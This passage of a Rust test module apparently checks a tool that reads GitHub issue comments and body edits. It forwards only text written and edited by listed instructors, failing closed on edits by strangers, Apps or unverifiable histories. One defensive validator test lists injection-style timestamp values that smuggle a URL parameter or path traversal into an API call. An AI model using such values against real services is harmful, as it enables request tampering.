                    created_at: "2026-10-04T10:13:16Z".into(),
                    body: "please use serde".into(),
                }],
                body_edit: None,
                dropped: vec![],
            }
        );
        assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);
    }

    #[test]
    fn activity_returns_the_comment_and_the_body_edit_of_an_instructor_with_the_exact_calls() {
        let fake = answering(&[
            r#"[{"id":5,"node_id":"IC_5","user":{"login":"rawphp"},"created_at":"2026-10-04T10:13:17Z","updated_at":"2026-10-04T10:13:17Z","body":"hi"}]"#.into(),
            r#"{"data":{"repository":{"issue":{"body":"b","lastEditedAt":"2026-10-04T10:13:18Z","editor":{"__typename":"User","login":"rawphp"},"userContentEdits":{"totalCount":2,"nodes":[{"editedAt":"2026-10-04T10:13:18Z","editor":{"__typename":"User","login":"rawphp"}},{"editedAt":"2026-10-04T10:00:00Z","editor":{"__typename":"User","login":"rawphp"}}]}}}}}"#.into(),
        ]);
        let activity = fake
            .activity_since(REPO, 6, "2026-10-04T10:13:16Z", &names(&["rawphp"]))
            .unwrap();
        assert_eq!(
            activity,
            Activity {
                comments: vec![Comment {
                    id: "5".into(),
                    author: "rawphp".into(),
                    created_at: "2026-10-04T10:13:17Z".into(),
                    body: "hi".into(),
                }],
                body_edit: Some(BodyEdit {
                    edited_at: "2026-10-04T10:13:18Z".into(),
                    editor: "rawphp".into(),
                    body: "b".into(),
                }),
                dropped: vec![],
            }
        );
        let calls = fake.calls();
        assert_eq!(calls.len(), 2);
        assert_eq!(
            calls[0],
            args(&[
                "api",
                "repos/rawphp/softfac/issues/6/comments?since=2026-10-04T10:13:16Z&per_page=100",
                "--paginate"
            ])
        );
        assert_eq!(calls[1][..2], args(&["api", "graphql"])[..]);
    }

    #[test]
    fn the_activity_query_asks_only_for_the_body_edit() {
        for field in [
            "body",
            "lastEditedAt",
            "body lastEditedAt editor { __typename login }",
            "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
            "$owner",
            "$name",
            "$number",
        ] {
            assert!(ACTIVITY_QUERY.contains(field), "missing {field}");
        }
        assert!(!ACTIVITY_QUERY.contains("comments"));
    }

    #[test]
    fn the_comment_editor_query_asks_who_last_edited_a_comment_by_node_id() {
        for part in [
            "$ids: [ID!]!",
            "nodes(ids: $ids)",
            "... on Comment { id lastEditedAt",
            "editor { __typename login }",
            "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } }",
        ] {
            assert!(COMMENT_EDITOR_QUERY.contains(part), "missing {part}");
        }
    }

    #[test]
    fn the_activity_queries_are_softfacs_byte_for_byte() {
        assert_eq!(
            ACTIVITY_QUERY,
            "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { issue(number: $number) { body lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
        );
        assert_eq!(
            COMMENT_EDITOR_QUERY,
            "query($ids: [ID!]!) { nodes(ids: $ids) { ... on Comment { id lastEditedAt editor { __typename login } userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }"
        );
    }

    #[test]
    fn activity_returns_a_comment_that_is_only_on_a_later_page() {
        let page1 = rest_reply(&[rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first")]);
        let page2 = rest_reply(&[rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second")]);
        // One array per page, as `gh api --paginate` may print them.
        let paged = answering(&[format!("{page1}{page2}"), activity_body_reply("b", None)]);
        assert_eq!(ids_of(&activity_of(&paged, &["tom"])), vec!["1", "2"]);
        // One merged array.
        let merged = answering(&[
            rest_reply(&[
                rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first"),
                rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second"),
            ]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&merged, &["tom"])), vec!["1", "2"]);
    }

    #[test]
    fn activity_time_boundary_is_exclusive() {
        let fake = answering(&[
            rest_reply(&[
                rest_node(1, Some("tom"), "2026-10-04T09:59:59Z", "before"),
                rest_node(2, Some("tom"), ACT_SINCE, "equal"),
                rest_node(3, Some("tom"), "2026-10-04T10:00:01Z", "after"),
            ]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["3"]);
    }

    #[test]
    fn activity_ignores_a_comment_that_was_only_edited_after_since() {
        // The server filters on updated time; created_at must still be after `since`.
        let old = edited_rest_node(
            1,
            "tom",
            "2026-10-04T09:00:00Z",
            "2026-10-04T10:30:00Z",
            "later",
        );
        let fake = answering(&[rest_reply(&[old]), activity_body_reply("b", None)]);
        assert_eq!(activity_of(&fake, &["tom"]).comments, vec![]);
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn activity_keeps_only_instructors_case_insensitively() {
        let fake = answering(&[
            rest_reply(&[
                rest_node(1, Some("TomKaczocha"), "2026-10-04T10:01:00Z", "mixed case"),
                rest_node(
                    2,
                    Some("stranger"),
                    "2026-10-04T10:02:00Z",
                    "not one of ours",
                ),
                rest_node(
                    3,
                    Some("tomkaczocha-bot"),
                    "2026-10-04T10:03:00Z",
                    "prefix only",
                ),
            ]),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tomkaczocha"]);
        let kept: Vec<(&str, &str)> = activity
            .comments
            .iter()
            .map(|c| (c.id.as_str(), c.author.as_str()))
            .collect();
        assert_eq!(kept, vec![("1", "TomKaczocha")]);
    }

    #[test]
    fn activity_with_no_instructors_returns_nothing() {
        let fake = answering(&[
            rest_reply(&[rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "hi")]),
            activity_body_reply("b", Some(e("2026-10-04T10:05:00Z", "tom"))),
        ]);
        let activity = activity_of(&fake, &[]);
        assert_eq!(activity.comments, vec![]);
        assert_eq!(activity.body_edit, None);
    }

    #[test]
    fn activity_leaves_out_the_factorys_own_comments_whoever_wrote_them() {
        // The machine's user is also an instructor here, so authorship cannot tell them apart.
        let fake = answering(&[
            rest_reply(&[
                rest_node(
                    1,
                    Some("tom"),
                    "2026-10-04T10:01:00Z",
                    &format!("a question\n\n{MARKER}"),
                ),
                rest_node(
                    2,
                    Some("tom"),
                    "2026-10-04T10:02:00Z",
                    &format!("state\n\n{STATUS_MARKER}"),
                ),
                rest_node(3, Some("tom"), "2026-10-04T10:03:00Z", "a real instruction"),
            ]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["3"]);
    }

    // The runner's case; the second body is Foundry's own claim marker.
    #[test]
    fn a_claim_comment_by_an_instructor_is_never_read_as_feedback() {
        for body in [
            "Claimed by machine trilogy-mac.\n\n<!-- softfac:claim trilogy-mac -->",
            "Claimed by machine mac-1.\n\n<!-- foundry:claim owner__repo__6__1 mac-1 -->",
        ] {
            let fake = answering(&[
                rest_reply(&[rest_node(7, Some("tom"), LATER, body)]),
                activity_body_reply("b", None),
            ]);
            assert_eq!(activity_of(&fake, &["tom"]).comments, vec![], "{body}");
        }
    }

    mod a_ruling_comment {
        use super::*;
        use crate::factory::arbiter::{Ruling, Verdict, comment};

        fn posted() -> String {
            let run = foundry_proto::factory::RunId::new("owner/repo", 6, 1).unwrap();
            comment(
                &run,
                1,
                &"a".repeat(40),
                &[Ruling {
                    id: "F1".into(),
                    verdict: Verdict::Wrong,
                    reason: "the case is covered".into(),
                }],
            )
        }

        #[test]
        fn by_an_instructor_s_login_is_never_read_as_the_issue_s_feedback() {
            let fake = answering(&[
                rest_reply(&[
                    rest_node(7, Some("tom"), "2026-10-04T10:01:00Z", &posted()),
                    rest_node(
                        8,
                        Some("tom"),
                        "2026-10-04T10:02:00Z",
                        "settle F1: the foundry-arbiter ruling is right",
                    ),
                ]),
                activity_body_reply("b", None),
            ]);
            assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["8"]);
        }

        #[test]
        fn by_an_instructor_s_login_is_never_read_as_the_pull_request_s_feedback() {
            let body = posted();
            let got = read_feedback(&feedback_reply(
                &[review_node(
                    11,
                    "COMMENTED",
                    &body,
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &[],
                )],
                &[pr_comment_node(21, &body, "2026-10-04T11:00:00Z", "rawphp")],
            ));
            assert_eq!(got, vec![]);
        }
    }

    #[test]
    fn activity_ignores_deleted_authors_and_lists_the_comments_oldest_first() {
        let fake = answering(&[
            rest_reply(&[
                rest_node(3, Some("tom"), "2026-10-04T10:03:00Z", "third"),
                rest_node(4, None, "2026-10-04T10:04:00Z", "ghost"),
                rest_node(1, Some("tom"), "2026-10-04T10:01:00Z", "first"),
                rest_node(2, Some("tom"), "2026-10-04T10:02:00Z", "second"),
            ]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["1", "2", "3"]);
    }

    #[test]
    fn an_unedited_comment_costs_no_extra_call() {
        let fake = answering(&[
            rest_reply(&[rest_node(1, Some("tom"), WRITTEN, "hi")]),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["tom"])), vec!["1"]);
        assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);
    }

    #[test]
    fn a_comment_edited_by_an_instructor_is_kept_after_one_extra_call() {
        let fake = answering(&[
            rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "fixed")]),
            editor_reply(Some(e(EDIT_AT, "Tom"))),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(ids_of(&activity), vec!["7"]);
        assert_eq!(activity.comments[0].body, "fixed");
        assert_eq!(
            fake.calls(),
            vec![
                comments_call(),
                editor_call(&ids(&["IC_7"])),
                body_edit_call()
            ]
        );
    }

    #[test]
    fn the_real_comment_edit_history_shape_is_read() {
        let real = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":"2026-10-04T10:20:00Z","editor":{"__typename":"User","login":"rawphp"},"userContentEdits":{"totalCount":2,"nodes":[{"editedAt":"2026-10-04T10:20:00Z","editor":{"__typename":"User","login":"rawphp"}},{"editedAt":"2026-10-04T10:01:00Z","editor":{"__typename":"User","login":"rawphp"}}]}}]}}"#;
        let fake = answering(&[
            rest_reply(&[edited_rest_node(7, "rawphp", WRITTEN, EDIT_AT, "x")]),
            real.into(),
            activity_body_reply("b", None),
        ]);
        assert_eq!(ids_of(&activity_of(&fake, &["rawphp"])), vec!["7"]);
    }

    #[test]
    fn a_comment_edited_by_a_non_instructor_or_a_deleted_account_is_dropped_as_edited_by_someone_else()
     {
        // A collaborator with write access can edit an instructor's comment.
        let fake = answering(&[
            rest_reply(&[
                edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "rewritten"),
                rest_node(8, Some("tom"), "2026-10-04T10:02:00Z", "plain"),
            ]),
            editor_reply(Some(e(EDIT_AT, "stranger"))),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(ids_of(&activity), vec!["8"]);
        assert_eq!(
            activity.dropped,
            vec![drop_of("7", DropReason::EditedByOther)]
        );
        assert_eq!(
            dropped_after(&editor_reply(Some(e(EDIT_AT, NOBODY)))),
            vec![drop_of("7", DropReason::EditedByOther)]
        );
    }

    #[test]
    fn a_comment_any_non_instructor_edited_is_dropped_though_an_instructor_edited_it_last() {
        // There is no `since` here: the comment is the instructor's own text from the start.
        let other = vec![drop_of("7", DropReason::EditedByOther)];
        assert_eq!(
            dropped_after(&editor_reply_history(
                Some(e(EDIT_AT, "tom")),
                &[e("2026-10-04T09:00:00Z", "stranger"), e(EDIT_AT, "tom")]
            )),
            other
        );
        assert_eq!(
            dropped_after(&editor_reply_history(
                Some(e(EDIT_AT, "tom")),
                &[
                    e("2026-10-04T10:05:00Z", "tom"),
                    e("2026-10-04T10:10:00Z", "stranger"),
                    e(EDIT_AT, "tom")
                ]
            )),
            other
        );
        assert_eq!(
            dropped_after(&editor_reply_history(
                Some(e(EDIT_AT, "tom")),
                &[e("2026-10-04T10:05:00Z", NOBODY), e(EDIT_AT, "tom")]
            )),
            other
        );
        // The page shows the stranger's edit, so the length does not hide it.
        assert_eq!(
            dropped_after(&editor_reply_raw(
                Some(e(EDIT_AT, "tom")),
                &[e(EDIT_AT, "tom"), e("2026-10-04T10:10:00Z", "stranger")],
                150,
                "IC_7"
            )),
            other
        );
    }

    #[test]
    fn a_comment_only_instructors_edited_or_never_edited_is_kept() {
        assert!(kept_after(&editor_reply_history(
            Some(e(EDIT_AT, "Tom")),
            &[e("2026-10-04T10:05:00Z", "tom"), e(EDIT_AT, "Tom")]
        )));
        // `lastEditedAt` null, with an empty history or with only the creation entry.
        assert!(kept_after(&editor_reply_history(None, &[])));
        assert!(kept_after(&editor_reply_history(
            None,
            &[e(CREATED, "tom")]
        )));
        // `updated_at` also moves for reasons other than the body: GitHub then has no edit.
        assert!(kept_after(&editor_reply(None)));
    }

    #[test]
    fn a_history_too_long_to_check_drops_the_comment_as_unverifiable() {
        let times: Vec<String> = (0..100)
            .map(|i| format!("2026-10-04T10:{}:{}Z", pad(2 + i / 60), pad(i % 60)))
            .collect();
        let edits = |n: usize| -> Vec<Edit> { times[..n].iter().map(|t| e(t, "tom")).collect() };
        // 99 entries are whole; a full page may hide more.
        assert!(kept_after(&editor_reply_history(
            Some(e(&times[98], "tom")),
            &edits(99)
        )));
        assert_eq!(
            dropped_after(&editor_reply_history(
                Some(e(&times[99], "tom")),
                &edits(100)
            )),
            vec![drop_of("7", DropReason::Unverifiable)]
        );
        // A total larger than the page.
        let nodes = [e(EDIT_AT, "tom"), e(CREATED, "tom")];
        assert!(kept_after(&editor_reply_raw(
            Some(e(EDIT_AT, "tom")),
            &nodes,
            2,
            "IC_7"
        )));
        assert_eq!(
            dropped_after(&editor_reply_raw(
                Some(e(EDIT_AT, "tom")),
                &nodes,
                5,
                "IC_7"
            )),
            vec![drop_of("7", DropReason::Unverifiable)]
        );
    }

    #[test]
    fn a_history_whose_newest_entry_is_not_the_latest_edit_is_unverifiable() {
        let last = e(EDIT_AT, "tom");
        let create = e(CREATED, "tom");
        let cases: [&[Edit]; 4] = [
            &[e("2026-10-04T10:19:00Z", "tom"), create],
            &[e(EDIT_AT, "amy"), create],
            &[create],
            &[],
        ];
        for nodes in cases {
            assert_eq!(
                dropped_after(&editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")),
                vec![drop_of("7", DropReason::Unverifiable)]
            );
        }
        assert!(kept_after(&editor_reply_raw(
            Some(last),
            &[e(EDIT_AT, "tom"), create],
            2,
            "IC_7"
        )));
    }

    #[test]
    fn a_comment_whose_last_editor_is_not_an_instructor_is_dropped_however_the_history_reads() {
        let create = e(CREATED, "tom");
        for who in [Who::User("stranger"), NOBODY] {
            let last = e(EDIT_AT, who);
            let cases: [&[Edit]; 4] = [
                &[],
                &[e(EDIT_AT, "tom"), create],
                &[e(EDIT_AT, "amy"), create],
                &[e(EDIT_AT, who), create],
            ];
            for nodes in cases {
                assert!(
                    !kept_after(&editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")),
                    "{}",
                    editor_reply_raw(Some(last), nodes, nodes.len(), "IC_7")
                );
            }
        }
    }

    #[test]
    fn a_comment_that_cannot_be_looked_up_or_is_gone_is_dropped_and_not_reported() {
        // No node id, and no `updated_at`: nothing to look up, so no call.
        let mut no_id = edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x");
        no_id["node_id"] = Value::Null;
        let mut no_update = rest_node(8, Some("tom"), WRITTEN, "y");
        no_update["updated_at"] = Value::Null;
        no_update["node_id"] = Value::Null;
        let fake = answering(&[
            rest_reply(&[no_id, no_update]),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(activity.comments, vec![]);
        assert_eq!(activity.dropped, vec![]);
        assert_eq!(fake.calls(), vec![comments_call(), body_edit_call()]);

        // The lookup answers `null` for a comment that is gone.
        let gone = answering(&[
            rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]),
            r#"{"data":{"nodes":[null]}}"#.into(),
            activity_body_reply("b", None),
        ]);
        let gone_activity = activity_of(&gone, &["tom"]);
        assert_eq!(gone_activity.comments, vec![]);
        assert_eq!(gone_activity.dropped, vec![]);
    }

    #[test]
    fn only_edited_comments_by_instructors_are_looked_up_in_one_call_oldest_first() {
        let fake = answering(&[
            rest_reply(&[
                edited_rest_node(9, "tom", "2026-10-04T10:03:00Z", EDIT_AT, "c"),
                edited_rest_node(8, "stranger", "2026-10-04T10:02:00Z", EDIT_AT, "not ours"),
                edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "a"),
                rest_node(5, Some("stranger"), "2026-10-04T10:04:00Z", "plain"),
            ]),
            // GitHub promises no order for the nodes.
            editors_reply(&[
                editor_reply_for(Some(e(EDIT_AT, "stranger")), "IC_9"),
                editor_reply(Some(e(EDIT_AT, "tom"))),
            ]),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(ids_of(&activity), vec!["7"]);
        assert_eq!(
            activity.dropped,
            vec![drop_of("9", DropReason::EditedByOther)]
        );
        assert_eq!(
            fake.calls(),
            vec![
                comments_call(),
                editor_call(&ids(&["IC_7", "IC_9"])),
                body_edit_call()
            ]
        );
    }

    #[test]
    fn edited_comments_are_looked_up_100_to_a_call() {
        let numbers: Vec<u64> = (0..101).map(|i| 1000 + i).collect();
        let at = |i: usize| format!("2026-10-04T10:{}:{}Z", pad(i / 60), pad(i % 60));
        let answer = |some: &[u64]| {
            editors_reply(
                &some
                    .iter()
                    .map(|id| editor_reply_for(Some(e(EDIT_AT, "tom")), &format!("IC_{id}")))
                    .collect::<Vec<_>>(),
            )
        };
        let nodes: Vec<Value> = numbers
            .iter()
            .enumerate()
            .map(|(i, id)| edited_rest_node(*id, "tom", &at(i + 1), EDIT_AT, "x"))
            .collect();
        let fake = answering(&[
            rest_reply(&nodes),
            answer(&numbers[..100]),
            answer(&numbers[100..]),
            activity_body_reply("b", None),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(activity.comments.len(), 101);
        let node_ids: Vec<String> = numbers.iter().map(|id| format!("IC_{id}")).collect();
        assert_eq!(
            fake.calls(),
            vec![
                comments_call(),
                editor_call(&node_ids[..100]),
                editor_call(&node_ids[100..]),
                body_edit_call()
            ]
        );
    }

    #[test]
    fn dropped_comments_are_listed_oldest_first_beside_the_forwardable_ones_and_the_body_edit_is_left_alone()
     {
        let fake = answering(&[
            rest_reply(&[
                edited_rest_node(9, "tom", "2026-10-04T10:03:00Z", EDIT_AT, "c"),
                rest_node(8, Some("tom"), "2026-10-04T10:02:00Z", "kept"),
                edited_rest_node(7, "tom", "2026-10-04T10:01:00Z", EDIT_AT, "a"),
            ]),
            editors_reply(&[
                editor_reply(Some(e(EDIT_AT, "stranger"))),
                editor_reply_raw(Some(e(EDIT_AT, "tom")), &[], 0, "IC_9"),
            ]),
            activity_body_reply("new body", Some(e(EDIT_AT, "tom"))),
        ]);
        let activity = activity_of(&fake, &["tom"]);
        assert_eq!(ids_of(&activity), vec!["8"]);
        assert_eq!(
            activity.dropped,
            vec![
                drop_of("7", DropReason::EditedByOther),
                drop_of("9", DropReason::Unverifiable)
            ]
        );
        assert_eq!(
            activity.body_edit.map(|edit| edit.body).as_deref(),
            Some("new body")
        );
    }

    #[test]
    fn a_failing_or_unreadable_editor_lookup_is_an_error() {
        let list = rest_reply(&[edited_rest_node(7, "tom", WRITTEN, EDIT_AT, "x")]);
        let failing = FakeTracker::answering([Answer::ok(list.as_str()), Answer::fail(1, "boom")]);
        let error = activity_error(&failing, &["tom"]);
        assert_eq!(
            error,
            TrackerError::Other {
                kind: OtherKind::Failed,
                message: format!(
                    "`{}` exited with status 1: boom",
                    command_text(&editor_call(&ids(&["IC_7"])))
                )
            }
        );
        let old_shape = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":"2026-10-04T10:20:00Z","editor":{"login":"tom"}}]}}"#;
        let no_total = r#"{"data":{"nodes":[{"id":"IC_7","lastEditedAt":null,"editor":null,"userContentEdits":{"nodes":[]}}]}}"#;
        for bad in [
            old_shape,
            no_total,
            "nope",
            r#"{"errors":[{"message":"x"}]}"#,
        ] {
            let fake = answering(&[list.clone(), bad.into()]);
            let parse = activity_error(&fake, &["tom"]);
            assert!(
                is_parse_error_of(Some(parse), &editor_call(&ids(&["IC_7"]))),
                "{bad}"
            );
        }
    }

    #[test]
    fn a_body_edit_by_an_instructor_after_since_is_the_activitys_body_edit() {
        let fake = answering(&[
            "[]".into(),
            activity_body_reply("new body", Some(e("2026-10-04T10:30:00Z", "Tom"))),
        ]);
        assert_eq!(
            activity_of(&fake, &["tom"]).body_edit,
            Some(BodyEdit {
                edited_at: "2026-10-04T10:30:00Z".into(),
                editor: "Tom".into(),
                body: "new body".into(),
            })
        );
    }

    #[test]
    fn no_body_edit_when_its_editor_is_not_an_instructor_it_was_never_edited_or_it_is_not_after_since()
     {
        let body_edit_of =
            |reply: String| activity_of(&answering(&["[]".into(), reply]), &["tom"]).body_edit;
        assert_eq!(
            body_edit_of(activity_body_reply(
                "b",
                Some(e("2026-10-04T10:30:00Z", "stranger"))
            )),
            None
        );
        assert_eq!(body_edit_of(activity_body_reply("b", None)), None);
        assert_eq!(
            body_edit_of(activity_body_reply(
                "b",
                Some(e("2026-10-04T09:30:00Z", "tom"))
            )),
            None
        );
        assert_eq!(
            body_edit_of(activity_body_reply("b", Some(e(ACT_SINCE, "tom")))),
            None
        );
    }

    #[test]
    fn a_strangers_edit_after_since_keeps_the_body_from_being_forwarded_whoever_edited_last() {
        // The body shown is the whole current body: a stranger's edit followed by an
        // instructor's typo fix would carry the stranger's text under the instructor's name.
        let last = e("2026-10-04T10:40:00Z", "tom");
        let history = [
            e(CREATED, "tom"),
            e("2026-10-04T10:30:00Z", "stranger"),
            last,
        ];
        let fake = answering(&[
            "[]".into(),
            body_reply_raw("b", Some(last), &newest_first(&history), 3),
        ]);
        assert_eq!(activity_of(&fake, &["tom"]).body_edit, None);
        // An edit before since by a stranger does not matter.
        let early = [e(CREATED, "stranger"), e("2026-10-04T10:30:00Z", "tom")];
        let fine = answering(&[
            "[]".into(),
            body_reply_raw(
                "b",
                Some(e("2026-10-04T10:30:00Z", "tom")),
                &newest_first(&early),
                2,
            ),
        ]);
        assert_eq!(
            activity_of(&fine, &["tom"])
                .body_edit
                .map(|edit| edit.edited_at)
                .as_deref(),
            Some("2026-10-04T10:30:00Z")
        );
    }

    #[test]
    fn a_strangers_edit_in_the_same_second_as_since_keeps_the_body_from_being_forwarded() {
        // Timestamps have no finer order than the second, so a stranger's edit in the second of
        // `since` may have come after the last read: fail closed, as `text_changes_since` does.
        let body_edit_with_stranger_at = |at: &str| {
            let last = e("2026-10-04T10:05:00Z", "tom");
            let history = [e(CREATED, "tom"), e(at, "stranger"), last];
            let fake = answering(&[
                "[]".into(),
                body_reply_raw("b", Some(last), &newest_first(&history), 3),
            ]);
            activity_of(&fake, &["tom"]).body_edit
        };
        assert_eq!(body_edit_with_stranger_at(ACT_SINCE), None);
        assert_eq!(
            body_edit_with_stranger_at("2026-10-04T09:59:59Z")
                .map(|edit| edit.edited_at)
                .as_deref(),
            Some("2026-10-04T10:05:00Z")
        );
    }

    #[test]
    fn a_body_edit_by_an_app_with_an_instructors_login_is_not_forwarded() {
        let app = bot("tom");
        let at = "2026-10-04T10:30:00Z";
        // The last editor is the App.
        let last_bot = e(at, app);
        let a = answering(&[
            "[]".into(),
            body_reply_raw(
                "b",
                Some(last_bot),
                &newest_first(&[e(CREATED, "tom"), last_bot]),
                2,
            ),
        ]);
        assert_eq!(activity_of(&a, &["tom"]).body_edit, None);
        // The last editor is the person, but the App edited in between: the whole body is shown.
        let last = e("2026-10-04T10:40:00Z", "tom");
        let history = [e(CREATED, "tom"), last_bot, last];
        let b = answering(&[
            "[]".into(),
            body_reply_raw("b", Some(last), &newest_first(&history), 3),
        ]);
        assert_eq!(activity_of(&b, &["tom"]).body_edit, None);
        // An editor that does not say what it is fails closed.
        let bare = body_reply_raw(
            "b",
            Some(e(at, "tom")),
            &newest_first(&[e(CREATED, "tom"), e(at, "tom")]),
            2,
        )
        .replace(r#""__typename":"User","#, "");
        let c = answering(&["[]".into(), bare]);
        assert_eq!(activity_of(&c, &["tom"]).body_edit, None);
        // The guard on the last editor alone: an App last editor, a history that looks like the
        // person's.
        let guard = answering(&[
            "[]".into(),
            body_reply_raw(
                "b",
                Some(e(at, app)),
                &newest_first(&[e(CREATED, "tom"), e(at, "tom")]),
                2,
            ),
        ]);
        assert_eq!(activity_of(&guard, &["tom"]).body_edit, None);
        // The person alone is still forwarded.
        let d = answering(&["[]".into(), activity_body_reply("b", Some(e(at, "tom")))]);
        assert_eq!(
            activity_of(&d, &["tom"])
                .body_edit
                .map(|edit| edit.edited_at)
                .as_deref(),
            Some(at)
        );
    }

    #[test]
    fn a_comment_edited_by_an_app_with_an_instructors_login_is_dropped_once() {
        let app = bot("tom");
        assert_eq!(
            dropped_after(&editor_reply(Some(e(EDIT_AT, app)))),
            vec![drop_of("7", DropReason::EditedByOther)]
        );
        // The person edited last, but the App edited in between.
        let last = e("2026-10-04T10:25:00Z", "tom");
        let history = [e(CREATED, "tom"), e(EDIT_AT, app), last];
        assert_eq!(
            dropped_after(&editor_reply_history(Some(last), &history)),
            vec![drop_of("7", DropReason::EditedByOther)]
        );
        // The App edited last and the history is cut off: the last editor decides, not the
        // cut-off.
        let cut = [e(EDIT_AT, "tom"), e(CREATED, "tom")];
        assert_eq!(
            dropped_after(&editor_reply_raw(Some(e(EDIT_AT, app)), &cut, 5, "IC_7")),
            vec![drop_of("7", DropReason::EditedByOther)]
        );
    }

    #[test]
    fn a_body_edit_history_that_may_be_cut_off_or_whose_newest_entry_is_not_the_latest_edit_is_not_forwarded()
     {
        let last = e("2026-10-04T10:05:00Z", "tom");
        let body_edit =
            |reply: String| activity_of(&answering(&["[]".into(), reply]), &["tom"]).body_edit;
        // A total one above the page: one edit is hidden.
        let nodes = [last, e(CREATED, "tom")];
        assert!(body_edit(body_reply_raw("b", Some(last), &nodes, 2)).is_some());
        assert!(body_edit(body_reply_raw("b", Some(last), &nodes, 3)).is_none());
        // A full page, even when only its newest entry is after since.
        let older: Vec<String> = (0..99)
            .map(|i| format!("2026-10-04T09:{}:{}Z", pad(i / 60), pad(i % 60)))
            .collect();
        let mut page = vec![last];
        page.extend(older.iter().rev().map(|t| e(t, "tom")));
        assert_eq!(page.len(), 100);
        assert!(body_edit(body_reply_raw("b", Some(last), &page, 100)).is_none());
        assert!(body_edit(body_reply_raw("b", Some(last), &page[..99], 99)).is_some());
        // The newest entry is not the latest edit.
        assert!(
            body_edit(body_reply_raw(
                "b",
                Some(last),
                &[e("2026-10-04T10:04:00Z", "tom"), e(CREATED, "tom")],
                2
            ))
            .is_none()
        );
        assert!(body_edit(body_reply_raw("b", Some(last), &[], 0)).is_none());
    }

    #[test]
    fn activity_errors_name_the_call_that_failed_and_a_failed_comments_call_makes_no_second() {
        let comments = FakeTracker::answering([Answer::fail(1, "Not Found")]);
        let failed = activity_error(&comments, &["tom"]);
        assert_eq!(
            failed,
            TrackerError::Other {
                kind: OtherKind::Failed,
                message: format!(
                    "`{}` exited with status 1: Not Found",
                    command_text(&comments_call())
                )
            }
        );
        assert_eq!(comments.calls().len(), 1);

        let body = FakeTracker::answering([
            Answer::ok("[]"),
            Answer::fail(1, "Could not resolve to an Issue"),
        ]);
        let body_failed = activity_error(&body, &["tom"]);
        assert_eq!(
            body_failed,
            TrackerError::Other {
                kind: OtherKind::Failed,
                message: format!(
                    "`{}` exited with status 1: Could not resolve to an Issue",
                    command_text(&body_edit_call())
                )
            }
        );

        for bad in [
            "nope",
            r#"{"data":{"repository":null}}"#,
            r#"{"errors":[{"message":"x"}]}"#,
        ] {
            let fake = answering(&["[]".into(), bad.into()]);
            let error = activity_error(&fake, &["tom"]);
            assert!(is_parse_error_of(Some(error), &body_edit_call()), "{bad}");
        }

        let not_json = answering(&["not json".into()]);
        let parse = activity_error(&not_json, &["tom"]);
        assert!(is_parse_error_of(Some(parse), &comments_call()));

        let spawn = FakeTracker::answering([Answer::NotStarted("no such file".into())]);
        assert_eq!(
            activity_error(&spawn, &["tom"]),
            TrackerError::Other {
                kind: OtherKind::NotStarted,
                message: format!(
                    "cannot start `{}`: no such file",
                    command_text(&comments_call())
                )
            }
        );
    }

    #[test]
    fn activity_with_a_malformed_repo_is_a_parse_error_without_calling_gh() {
        let fake = FakeTracker::new();
        let error = fake
            .activity_since("no-slash", 6, ACT_SINCE, &names(&["tom"]))
            .unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output"))
        );
        assert!(fake.calls().is_empty());
    }

    #[test]
    fn activity_with_a_malformed_since_is_a_parse_error_without_calling_gh() {
        for bad in [
            "",
            "yesterday",
            "2026-10-04",
            "2026-10-04T10:00:00",
            "2026-10-04T10:00:00+10:00",
            "2026-10-04 10:00:00Z",
            "2026-10-04T10:00:00.000Z",
            "2026-10-04T10:00:00Z&per_page=1",
            "2026-10-04T10:00:00Z/../../x",
            "2026-10-04T10:00:00Z\n",
            "2026-1O-04T10:00:00Z",
            " 2026-10-04T10:00:00Z",
            "２０２６-10-04T10:00:00Z",
        ] {
            let fake = FakeTracker::new();
            let error = fake
                .activity_since(REPO, 6, bad, &names(&["tom"]))
                .unwrap_err();
            assert!(
                matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output")),
                "{bad:?}"
            );
            assert!(fake.calls().is_empty(), "{bad:?}");
        }
    }

    // ---- pr_feedback ----

